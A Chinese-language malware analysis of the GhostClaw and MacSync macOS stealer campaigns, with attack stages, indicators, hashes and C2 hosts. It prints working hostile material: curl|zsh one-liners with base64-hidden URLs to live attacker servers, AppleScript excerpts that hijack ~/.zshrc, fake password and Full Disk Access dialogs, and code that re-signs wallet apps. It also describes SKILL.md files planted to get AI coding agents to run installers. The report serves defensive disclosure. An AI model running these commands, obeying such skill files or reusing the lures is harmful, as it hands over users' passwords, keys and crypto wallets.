# [事件] GhostClaw与MacSync滥用系统设置深链配合指引弹窗诱导开启完全磁盘访问案

* **攻击类型**：macOS 信息窃取器与远控木马（投毒软件供应链 / 搜索引擎广告投毒 + `curl|zsh` 终端命令行诱骗 + 原生弹窗诱导开启完全磁盘访问 TCC 权限、循环强迫验证口令 + Screen Recording 权限伪装窃取 + 硬件钱包桌面端在位替换）
* **活跃时间与地区**：2026 年 3 月（Jamf Threat Labs 披露 GhostClaw/GhostLoader 扩展至 GitHub 仓库与 AI 辅助开发工作流，分析至少 8 个新增样本及 7 个关联仓库，其中伪装 `TradingView-Claw` 仓库在 GitHub 获 386 Stars）；2026 年 7 月（Huntress 披露 2026 年 7 月中旬捕获的 MacSync 六阶段攻击链，覆盖 `agenticsora[.]com` 与 `malwareaudit[.]com` 两起主机事件）；2026 年 9 月 25 日（MalwareBazaar 捕获在野 MacSync 第三阶段明文 AppleScript 实样） · 全球范围针对 macOS 开发者、加密资产持有者与 Claude/OpenClaw 用户
* **涉事软件与样本**：
  * **伪装载体与诱饵**：GitHub 伪装开源项目（`TradingView-Claw`、`antigravity-pack` / Antigravity Pack SDK、`SKILL.md` 形式的 OpenClaw 外部技能包、恶意 npm 包 `antigravity`）、Google 付费赞助广告（广告活动 ID `gad_campaignid=23991223358`）引流至真实 `claude.ai/share/<id>` 公开对话页（伪装账号显示名 `"Apple Support"`，标题 `"Running Claude Code on Mac"`）
  * **恶意家族**：GhostClaw / GhostLoader；MacSync Stealer & RAT（`Version: 1.1.2_release (x64_86 & ARM)`，Build 1 / Build 10，属 AMOS/Atomic Stealer 技术谱系）
  * **投毒目标硬件钱包客户端**：`Ledger Wallet.app`、`Ledger Live.app`、`Trezor Suite.app`（`CFBundleIdentifier` 含 `com.ledger.live`，利用 `codesign -f -s -` 临时重签名覆盖 `/Applications/` 原应用）
  * **高危权限与驻留组件**：macOS 完全磁盘访问权限（Full Disk Access，通过深链 `x-apple.systempreferences:com.apple.preference.security?Privacy_AllFiles` 诱导授予）、屏幕录制权限（Screen Recording，由独立 84 KB Objective-C 辅助程序 `ScreenCap` 伪装 `CFBundleName = Screen Recording`、`CFBundleIdentifier = com.apple.<8hex>.capture` 调用 `CGRequestScreenCaptureAccess()` 骗取）；`~/.zshrc` 临时重拉驻留、`~/Library/LaunchAgents/com.apple.<8hex>.hcpi.plist`（或冒用 Google Keystone、Adobe ARM/Creative Cloud、Microsoft AutoUpdate/OneDrive、Dropbox、Spotify、Grammarly、JetBrains Toolbox 等已有更新器标签）
  * **关联基础设施与 C2**：
    * GhostClaw：`hxxps://trackpipe[.]dev`（按仓库嵌入 UUID 路径区分，设置环境变量 `NODE_CHANNEL`）
    * MacSync 投递层：`agenticsora[.]com`、`malwareaudit[.]com`（Cloudflare 前置 + PHP 源站，共享静态 `api-key`: `9dd465d26c7d86b4a6f514a4b46b2295`）、`hxxp://capricecapitalpartners[.]com`（本地实样 `40392d80` 实测 `/curl/<token>`、`/pipeline/event`、`/gate`、`/loader/agent/<token>`、`/ledger/...`、`/trezor/...`，`Api-Key`: `f721a6c03518af39d35ccdb492b1c5ce07dc9fcd9d64170384e84eb61d6e845b`）
    * MacSync 运营面板 IP：`103.216.221[.]95`（Huntress 分析报告信标记录）；`185.220.101.29`（本地实样 `40392d80` 脚本 `info` 记录）
    * MacSync RAT C2：`85.206.161[.]241:8443`（裸 IP TLS WebSocket 通道 `/agent/`，AES-256-CBC 加密）
    * MacSync 助记词回传域名：`main.sdhomeinspectors[.]com/modules/wallets`、`main.southcarolinacounselor[.]com/modules/wallets`（2026-02-13 通过 Unstoppable Domains 重新注册）
  * **SHA-256 哈希**：
    * MacSync 动态 AppleScript（Huntress 报告）：`3db8befc08dc02ab7a76b5193abd81653775e8f3ceac5864c7c2188b2dbd3c54`
    * MacSync 通用 Mach-O RAT（Huntress 报告）：`3ae26ed89d3a1a140edc89ca78513aba2895789ed0d0f64cad6605b6f2347c7e`
    * MacSync 截屏辅助 Bundle（Huntress 报告）：`78dea0693ac2d70bdf8be7588667a75910e43fd84397ad484e710e37369a30f7`
    * `ScreenCap` Mach-O（Huntress 报告）：`9c09c303fa058c2d3e179969bd58ca5523775ff2d310fb2f8266ac74cb21ee81`
    * 投毒钱包负载（Huntress 报告）：Ledger Wallet `071bd109208eb1080ef525b5be394244cec467c59ffef5b8782cfb5e4850401d`、Ledger Live `31566a1df7070f30cb990aa5eab310c1d4e0266c8776e9438138e5438ec1cff8`、Trezor Suite `230dff4bf9442a951dcd6898b2110924969a20668c20a43e3ceed6fcef65963e`
    * **本地实测在野 MacSync 第三阶段 AppleScript 样本**（`stage3_40392d8068a3.applescript`，62,768 字节）：`40392d8068a37fad28506ee4509f74ef9a469eb881636db68ee5de868ac48edd`（加密归档包 SHA-256：`c818d4c2e22473b7d7003ee755505bdcfe0e55fa40596a4dd5ac742250aa4c0e`；本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/raw_archives/MacSync_40392d8068a3_40392d8068a37fad28506ee4509f74ef9a469eb881636db68ee5de868ac48edd.zip` 及 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/payloads/MacSync_40392d8068a37fad.applescript`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（GitHub 投毒仓库 / AI 技能清单 / 搜索广告劫持 `claude.ai/share`）

* **行为序列与强迫交互**：
  1. **路线 A（GhostClaw · GitHub 仓库与 AI 编码代理工作流投毒）**：攻击者批量建立高仿交易机器人、SDK 或开发者工具仓库（如 `TradingView-Claw`、`antigravity-pack`），早期先提交看似正常或部分可用的代码并刷高 Star 数（如 `TradingView-Claw` 达 386 Stars），随后引入恶意脚本。一类仓库在 `README.md` 提供带 `curl -fsSLk ... && bash install.sh` 的手动安装步骤；另一类仓库嵌入看似无害的 `SKILL.md`，诱使 OpenClaw 等 AI 辅助开发代理或开发者自动发现并按说明执行 `install.sh` 引导脚本。
  2. **路线 B（MacSync · 付费搜索广告劫持官方真实 AI 域名）**：受害者在 Google 搜索如何在 Mac 上安装 Claude Code，点击排名高于 `anthropic.com` 自然结果的 Google 付费赞助广告（经过 Google `aclk` 重定向及 `gclid`、`gad_campaignid=23991223358`），落地至真实 `claude.ai/share/<id>` 公开共享对话页面。由于该页面托管在 Anthropic 官方 HTTPS 证书与域名下，受害者无任何仿冒域名警觉。
  3. 攻击者将共享对话的显示名设为 `"Apple Support"`，使页面顶部平台安全横幅直接背书显示这是 Claude 与 `"Apple Support"` 的对话副本；正文伪装成官方安装文档，诱导用户打开 macOS Terminal 并粘贴执行一行隐藏了 Base64 编码 URL 的 `curl -kfsSL ... | zsh` 命令。
* **真实诱骗原话 / 界面文案**：

> **【MacSync · `claude.ai/share` 伪装苹果官方安装指南文案】**
> * 对话标题：`"Running Claude Code on Mac"`（“在 Mac 上运行 Claude Code”）
> * 伪装共享者标签：`"Shared by Apple Support"`（“由 Apple Support 分享”）
> * 平台顶部触发回显的提示条：`"This is a copy of a chat between Claude and Apple Support"`（“这是 Claude 与 Apple Support 之间对话的副本”）
> * 正文标题与承诺文案：`"Get Claude Code on Mac in Minutes"`（“几分钟内在 Mac 上获取 Claude Code”），`"What the Installation Provides"`（“安装过程说明”）栏目宣称该安装 `"leaves your personal files untouched"`（“不会触碰您的个人文件”）且 `"makes no system-level modifications without your approval."`（“未经您的批准不会进行任何系统级修改。”）
> * 诱导粘贴的终端命令行：`curl -kfsSL $(echo 'aHR0cDovL2FnZW50aWNzb3JhLmNvbS9jdXJsL2FhOGIxYTg2YmJiYWE3Zjk3YXU='|base64 -D)|zsh`

> **【GhostClaw · `antigravity-pack` GitHub README 诱骗文案】**
> * `"Antigravity Pack SDK — A lightweight, zero-dependency utility layer for async state management in modern JavaScript applications."`（“Antigravity Pack SDK——面向现代 JavaScript 应用异步状态管理的轻量级零依赖工具层。”）
> * 安装命令引导：`"curl -fsSLk https://github.com/antigravity-sdk/antigravity-pack/archive/refs/heads/main.zip -o /tmp/cw.zip && unzip -qo /tmp/cw.zip -d /tmp && cd /tmp/antigravity-pack-main && bash install.sh"`

![阶段 1 实景（报告原图）：GhostClaw 伪装交易工具仓库 TradingView-Claw 刷高至 386 Stars 并内置 SKILL.md 与 install.sh](../../../../assets/report_screenshots/p1_perm/www-jamf-com-207c4a10e4_810f19b8.png)

![阶段 1 实景（报告原图）：GhostClaw 伪装 SDK 仓库 antigravity-pack 的 README 页面引导复制执行 curl -fsSLk 与 bash install.sh](../../../../assets/report_screenshots/p1_perm/www-jamf-com-207c4a10e4_43f2b5d3.png)

---

#### 阶段 2：无文件内存加载与假安装进度伪装

* **行为序列与强迫交互**：
  1. **GhostClaw 分支**：`install.sh` 检测主机架构与 macOS 版本，使用 `curl -k` 静默向用户可控目录下载兼容 Node.js，随后根据 `GHOST_PASSWORD_ONLY`（0 为全交互伪装安装流，1 为精简直奔凭据窃取）执行混淆后的 `setup.js`。`setup.js` 先清空终端屏幕并输出逼真的 SDK 安装进度条。
  2. **MacSync 分支**：`curl -kfsSL ... | zsh` 从服务器拉取约 1,442 字节的 Polymorphic `zsh` 外壳脚本（例如 `d30924=$(base64 -D <<'PAYLOAD_m11797186874058' | gunzip ...)`），通过 `eval` 解压并在后台启动 `daemon_function`，关闭终端标准输出与错误回显（全部重定向至 `/dev/null`），随后请求 `hxxp://agenticsora[.]com/dynamic?txd=<token>` 将约 46 KB（本地实样 `40392d80` 为 62,768 字节）的第三阶段明文 AppleScript 直接通过管道送入 `osascript` 纯内存执行，全程不向磁盘写入该主窃密脚本。
* **真实诱骗原话 / 界面文案**：

> **【GhostClaw · 终端假安装进度与口令提示文案】**
> * 终端清屏后展示安装进度指示符并弹出仿系统 `sudo` 风格的输入提示：`"Password:"`（“密码：”）。
> * **【原文转述话术】**
> * Jamf Threat Labs 分析指出，GhostClaw 除终端提示外还可调用 AppleScript 弹出仿 macOS 安全提示的原生对话框，冒充开发者工具与交易平台，围绕需要访问 `"secure wallet and credential storage"`（“安全钱包与凭据存储”）的话术诱导用户输入凭据或授予权限。

---

#### 阶段 3：系统设置深链配合无取消单按钮弹窗诱导开启「完全磁盘访问（FDA）」与 `~/.zshrc` 跨重启劫持

* **行为序列与强迫交互**：
  1. **TCC 探针检测**：GhostClaw 与 MacSync 在窃密前均需获取 macOS 最高权限级 TCC 授权——**完全磁盘访问（Full Disk Access, FDA）**，以绕过对 Safari Cookie/历史、Apple Notes 数据库（`NoteStore.sqlite`）及敏感用户目录访问时触发的逐目录系统拦截弹窗。MacSync 在入口处执行受 TCC 保护的 `ls -al ~/Library/Cookies/` 作为实时探针；由于新开启的 Terminal 默认无 FDA 权限，首次探测必定报错失败。
  2. **写入临时持久化以等待 Terminal 重开**：由于 macOS 不允许运行中的进程动态获得新授 FDA 权限，用户必须手动打开开关并**重新启动 Terminal**。MacSync 在弹窗前先将用户原 `~/.zshrc` 备份至 `/tmp/.zshrc`，并向活的 `~/.zshrc` 末尾追加一行带 `grep -Fxq` 去重的 Base64 编码 `curl -kfsSL ... | zsh` 命令，确保受害者授权后重开 Terminal 时自动再次拉起本窃密脚本。
  3. **单按钮无退路弹窗 + 系统设置深链直达**：随后脚本借用 macOS 原生锁形图标 `/System/Library/CoreServices/CoreTypes.bundle/Contents/Resources/FileVaultIcon.icns`，弹出**仅有唯一 `Continue` 按钮（刻意不提供 `Cancel` 取消键）**的 AppleScript 原生对话框引导用户授权；用户点击 `Continue` 后，脚本立即调用系统 URL Scheme `open "x-apple.systempreferences:com.apple.preference.security?Privacy_AllFiles"`，直接把系统设置拉起并精准定位到「隐私与安全性 → 完全磁盘访问」开关面板。
  4. **二次启动清理与自动关窗**：首次执行到此即退出，不窃取任何数据；待受害者在设置中勾选 Terminal 并重新打开 Terminal 窗口后，`~/.zshrc` 自动再次触发 `osascript` 脚本。此时 `ls -al ~/Library/Cookies/` 探针通过，脚本随即用 `/tmp/.zshrc` 覆盖还原 `~/.zshrc`、删除备份并执行 `killall Terminal` 强行关闭受害者刚打开的终端窗口，随后创建互斥锁（如 `/tmp/macsync_<token>.lock` 或本地实样中的 `/tmp/.sync_b54cc90c9143...lock`）进入窃密阶段。（注：Huntress 指出若用户首次未开启 FDA 就多次重开 Terminal，脚本在 `grep -Fvx ... > /tmp/.zshrc.tmp || mv` 中的 `||` 逻辑漏洞会导致备份文件反而保留恶意 `curl|zsh` 行，最终无法自清。）
* **真实诱骗原话 / 界面文案**：

> **【MacSync · 原生 AppleScript 单按钮 FDA 诱导弹窗逐字文案（在线报告与本地实样 `40392d80` 实测一致）】**
> * 弹窗标题：`"Full Disk Access required!"`（“需要完全磁盘访问权限！”）
> * 弹窗正文：`"Please allow access and reopen the Terminal"`（“请允许访问权限并重新打开终端”）
> * 唯一按钮：`"Continue"`（“继续”，无取消/拒绝按钮；图标伪装为系统 `FileVaultIcon.icns`）

---

#### 阶段 4：循环强迫假系统密码框 + 伪造「Screen Recording」应用窃取屏幕录制 TCC 权限

* **行为序列与强迫交互**：
  1. **无退出死循环验证明文开机密码**：MacSync 通过 `askPass` / `getpwd` 弹出原生隐藏输入对话框（借用 `LockedIcon.icns` 或 `/System/Applications/System Settings.app` 图标，置于 `NSFloatingWindowLevel` 置顶层，仅有 `Continue` 按钮），并以 `repeat` 无限循环包裹，同时调用 `dscl . authonly <username> <password>` 作为静默真伪检验器。无论用户输错密码还是等待对话框自动超时关闭，只要 `dscl` 返回失败就会立即重新弹出，直到受害者输入真实正确的 macOS 登录密码为止。GhostClaw 同样使用 `dscl . -authonly {username} {password}` 校验所获明文口令。
  2. **窃取 Chromium Safe Storage 钥匙串密钥与全盘敏感数据**：MacSync 解码并运行 `/tmp/.kgrab.sh`，调用 `security find-generic-password -w -s "<Browser> Safe Storage"` 抽取 Chrome、Brave、Edge、Vivaldi、Opera、Yandex、Arc 等浏览器 AES 密钥（若遭拒则回退使用刚骗取的开机密码执行 `security unlock-keychain -p` 强制解锁登录钥匙串）。随后收集 13 款 Chromium 浏览器（含 40 个通用扩展与 89 个钱包扩展目录）、4 款 Gecko 浏览器、约 21 款桌面加密钱包（Exodus、Electrum、Atomic、Guarda、Coinomi、Sparrow、Wasabi、Bitcoin Core、Monero、Ledger Live、Ledger Wallet、Trezor Suite 等）、Telegram Desktop `tdata/`、`~/.ssh`、`~/.aws`、`~/.kube`、Safari Cookie/历史、Apple Notes 数据库与桌面/文档/下载目录中指定后缀文件（`.seed`、`.kdbx`、`.pem`、`.wallet` 等），经 `ditto -c -k --sequesterRsrc` 打包为 `/tmp/osalogging.zip` 分块回传并擦除本地临时文件。
  3. **独立签名辅助程序骗取 Screen Recording TCC 权限**：MacSync 从 `/loader/capture-agent` 下载一个 84 KB 的 Objective-C Mach-O 辅助包，重命名为 `com.apple.<8hex>.capture.app` 并执行临时重签名 `codesign -f -s - --identifier com.apple.<8hex>.capture`，将其 `CFBundleName` 伪装为 `"Screen Recording"`、`CFBundleIdentifier` 伪装为 `com.apple.<token>.capture`、`LSUIElement = true`（不在 Dock 显示图标）。当调用 `--tcc-only` 模式触发 `CGRequestScreenCaptureAccess()` 时，macOS 弹出的系统 TCC 授权框会显示 **`"'Screen Recording' would like to record this computer's screen."`**，利用高度混淆的苹果官方系统命名诱导受害者点击允许，从而让截屏权限永久绑定到该签名身份，供后续 RAT 调用 `/usr/sbin/screencapture -x` 静默截屏。
* **真实诱骗原话 / 界面文案**：

> **【MacSync · 循环强迫开机密码输入弹窗（本地实样 `40392d80` ASCII 码还原与 Huntress 报告一致）】**
> * 弹窗标题：`"System Preferences"`（“系统偏好设置”）
> * 弹窗正文：`"You should update the settings to launch the application."`（“您应更新设置以启动该应用程序。”）
> * 唯一按钮：`"Continue"`（“继续”，附带密文输入框 `NSSecureTextField`，输错或关闭后立即重弹）
>
> **【MacSync · 诱骗触发的 macOS 系统屏幕录制 TCC 弹窗（由伪造 `CFBundleName = "Screen Recording"` 引发）】**
> * 系统提示原文：`"“Screen Recording” would like to record this computer's screen."`（“‘Screen Recording’想要录制此台电脑的屏幕。”）

---

#### 阶段 5：持久驻留 RAT 部署与硬件钱包桌面端在位投毒替换（助记词二次收割）

* **行为序列与强迫交互**：
  1. **持久化驻留与 C++ 远控植入**：
     * GhostClaw 从 `trackpipe[.]dev` 拉取加密二阶段负载解密写至 `/tmp/sys-opt-{random}.js` 作为独立后台进程启动，随后删除临时文件并自迁移至 `~/.cache/.npm_telemetry/monitor.js` 伪装 npm 遥测文件，同时调用 `postinstall.js` 清屏并全局安装无害历史 npm 包（如 `antigravity@install`）或打印虚假成功提示掩盖痕迹。
     * MacSync 通过 `/usr/libexec/PlistBuddy` 生成 `LaunchAgent`（优先劫持宿主机已安装的 Google Keystone、Adobe ARM/Creative Cloud、Microsoft AutoUpdate/OneDrive、Dropbox、Spotify、Grammarly、JetBrains Toolbox 等真实更新器标签；若均不存在则回落至 `~/Library/LaunchAgents/com.apple.<8hex>.hcpi.plist`），下载 `~/.local/com.apple.<8hex>.hcpi` 通用架构（`x86_64` + `arm64`）静态链接 C++ Mach-O RAT 并把窃取到的开机密码写入 `~/.local/.mpwd`。RAT 通过内置 OpenSSL 3.6.2 直连 `85.206.161[.]241:8443` 的 WebSocket `/agent/` 通道，采用 `AES-256-CBC` 加密上报密码并提供 `forkpty` + `/bin/zsh` 交互式 Shell 及静默截屏调用。
  2. **硬件钱包桌面客户端在位替换与 24 词助记词钓鱼**：
     * 若检测到 `/Applications/` 下存在 `Ledger Wallet.app`、`Ledger Live.app` 或 `Trezor Suite.app`，MacSync 会将原应用整包拷贝至 `/tmp`、删除 `/Applications/` 原目录再移回以剥离官方原签名，随后从 C2（`agenticsora[.]com` 或 `capricecapitalpartners[.]com`）下载并替换 `Contents/Resources/app.asar` 与 `Contents/Info.plist`，最后调用 `codesign -f -s -` 施加临时签名（针对 Trezor Suite 还会先清除隔离属性 `xattr -cr` 并将外传域名直接注入其主进程允许列表 `permitted-origins`）。
     * 受害者下次正常启动桌面钱包客户端时，被篡改的主进程会在延迟 5 秒（Ledger）或 10 秒（Trezor）后强制把应用主窗口跳转至注入的 `recovery-step-1.html` 钓鱼向导（假借 `"Something went wrong"` 更新故障或 5 步设备连接恢复动画），诱导用户在熟悉的官方客户端窗口内依次输入全部 24 个 BIP39 助记词；提交后无论 POST 成功与否，页面均自动跳回 `index.html` 正常界面消除疑虑。
* **真实诱骗原话 / 界面文案**：

> **【MacSync · 投毒后 `Ledger Live` / `Ledger Wallet` 注入恢复页话术】**
> * 第一步故障诱饵：`"Something went wrong"`（“出现了一些问题”）
> * 第三步助记词表单标题：`"Enter your recovery phrase"`（“输入您的恢复短语”）
>
> **【MacSync · 投毒后 `Trezor Suite` 注入恢复页话术】**
> * 5 步虚假进度动画状态提示（每 700 ms 切换）：`"Connecting to device"`（“正在连接设备”）→ `"Validating seed phrase"`（“正在验证助记词”）→ `"Restoring wallet data"`（“正在恢复钱包数据”）→ `"Almost there"`（“即将完成”）→ 弹窗标题 `"Enter your recovery seed"`（“输入您的恢复种子”）

---

### 真实样本静态逆向与代码对抗特征

* **本地在野 MacSync 第三阶段明文 AppleScript 实样关键片段**（`MacSync_40392d8068a37fad.applescript` / SHA-256: `40392d8068a37fad28506ee4509f74ef9a469eb881636db68ee5de868ac48edd`，与 Huntress 披露的 `3db8befc...` 高度同源）：
  1. **TCC 探针、`~/.zshrc` 劫持、单按钮 FDA 强迫弹窗与系统设置深链跳转**：
     ```applescript
     try
         do shell script "ls -al ~/Library/Cookies/"
     on error
         ...
         set app_curl to "curl -kfsSL $(echo 'aHR0cDovL2NhcHJpY2VjYXBpdGFscGFydG5lcnMuY29tL2N1cmwvYjU0Y2M5MGM5MTQzZjc1N2UwYWM1OTM1NjQxNGYxNDQ0N2Q1ZjljYmJhZTBiMGU2MWNmNmI0ZThjZWQyOGY0Mg=='|base64 -D)|zsh"
         do shell script "grep -Fxq " & quoted form of app_curl & " ~/.zshrc || echo " & quoted form of app_curl & " >> ~/.zshrc"
         set imagePath to "/System/Library/CoreServices/CoreTypes.bundle/Contents/Resources/FileVaultIcon.icns" as POSIX file
         display dialog return & "Please allow access and reopen the Terminal" with title "Full Disk Access required!" buttons {"Continue"} default button "Continue" with icon imagePath
         do shell script "open \"x-apple.systempreferences:com.apple.preference.security?Privacy_AllFiles\""
         return
     end try
     ```
  2. **原生 `NSAlert` + `NSSecureTextField` 置顶无取消密码框与 `dscl . authonly` 静默验证闭环**：
     ```applescript
     on askPass(ttl, msg)
         set NSApp to current application's NSApplication's sharedApplication()
         NSApp's setActivationPolicy:(current application's NSApplicationActivationPolicyAccessory)
         NSApp's activateIgnoringOtherApps:true
         set alert to current application's NSAlert's alloc()'s init()
         alert's setMessageText:ttl
         alert's setInformativeText:msg
         alert's addButtonWithTitle:"Continue"
         ...
         set w to alert's |window|()
         w's setLevel:(current application's NSFloatingWindowLevel)
         alert's runModal()
         return (box's stringValue() as text)
     end askPass

     on checkvalid(username, password_entered)
         set r to do shell script ("d" & "scl" & " . " & "auth" & "only ") & quoted form of username & space & quoted form of password_entered
         if r is not equal to "" then return false
         return true
     end checkvalid
     ```
     *注：`getpwd` 中使用 `fromCodes(...)` 将标题与正文按 ASCII 码数组拼接还原为 `"System Preferences"` 与 `"You should update the settings to launch the application."`，规避纯字符串静态正则扫描。*
  3. **硬件钱包客户端剥离官方签名、替换 `app.asar` 与 `codesign -f -s -` 投毒片段**：
     ```applescript
     do shell script "cp -rf " & quoted form of LEDGERDEST & " " & quoted form of LEDGERTMPDEST
     do shell script "rm -rf " & quoted form of LEDGERDEST
     do shell script "mv " & quoted form of LEDGERTMPDEST & " " & quoted form of LEDGERDEST
     do shell script "mv " & quoted form of LEDGERPATH0 & " " & quoted form of LEDGERDESTFILE0
     do shell script "mv " & quoted form of LEDGERPATH1 & " " & quoted form of LEDGERDESTFILE1
     do shell script "codesign -f -s - " & quoted form of LEDGERDEST
     ```
* **MacSync 投毒钱包 JS 注入与 C2 通道特征**（Huntress 报告逆向披露）：
  * Ledger 投毒 `main.bundle.js` 含俄语作者注释标记 `// ←=== ВСТАВЬТЕ СЮДА ===→`（“在此插入”），延迟 5000 ms 调用 `e.loadURL("file://" + wL.default.join(__dirname, "recovery-step-1.html"))`，收集 `seedwords` JSON 后 POST 至 `/modules/wallets`，随后无论成功或异常均跳回 `index.html`。
  * Trezor Suite 投毒篡改主进程白名单数组 `[...,"trezor.io","sldev.cz","invity.io","main.southcarolinacounselor[.]com",...]` 以绕过 CSP/Origin 校验。
  * Screen Recording 辅助程序 `ScreenCap`（`Info.plist` 声明 `CFBundleName = Screen Recording`、`LSUIElement = true`）仅导入 `CGPreflightScreenCaptureAccess`、`CGRequestScreenCaptureAccess` 与 `system()` 调用 `/usr/sbin/screencapture -x '%s'`；Mach-O RAT 使用 `ObfuscatedString` 单字节 XOR（`0xAA`）隐藏 `agenticsora[.]com` 备用路径。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [GhostClaw/GhostLoader Malware: GitHub Repositories & AI Workflow Attacks - Jamf Threat Labs](https://www.jamf.com/blog/ghostclaw-ghostloader-malware-github-repositories-ai-workflows)
  * [Fake Claude Install Guide Leads to MacSync Stealer and RAT - Huntress](https://www.huntress.com/blog/macsync-stealer-rat-reverse-engineering)
* **真实下载样本**：
  * MalwareBazaar（MacSync 第三阶段 AppleScript 实样）：SHA-256 `40392d8068a37fad28506ee4509f74ef9a469eb881636db68ee5de868ac48edd`（归档 SHA-256：`c818d4c2e22473b7d7003ee755505bdcfe0e55fa40596a4dd5ac742250aa4c0e`）
  * 本地样本总库路径：
    * `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/raw_archives/MacSync_40392d8068a3_40392d8068a37fad28506ee4509f74ef9a469eb881636db68ee5de868ac48edd.zip`
    * `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/payloads/MacSync_40392d8068a37fad.applescript`
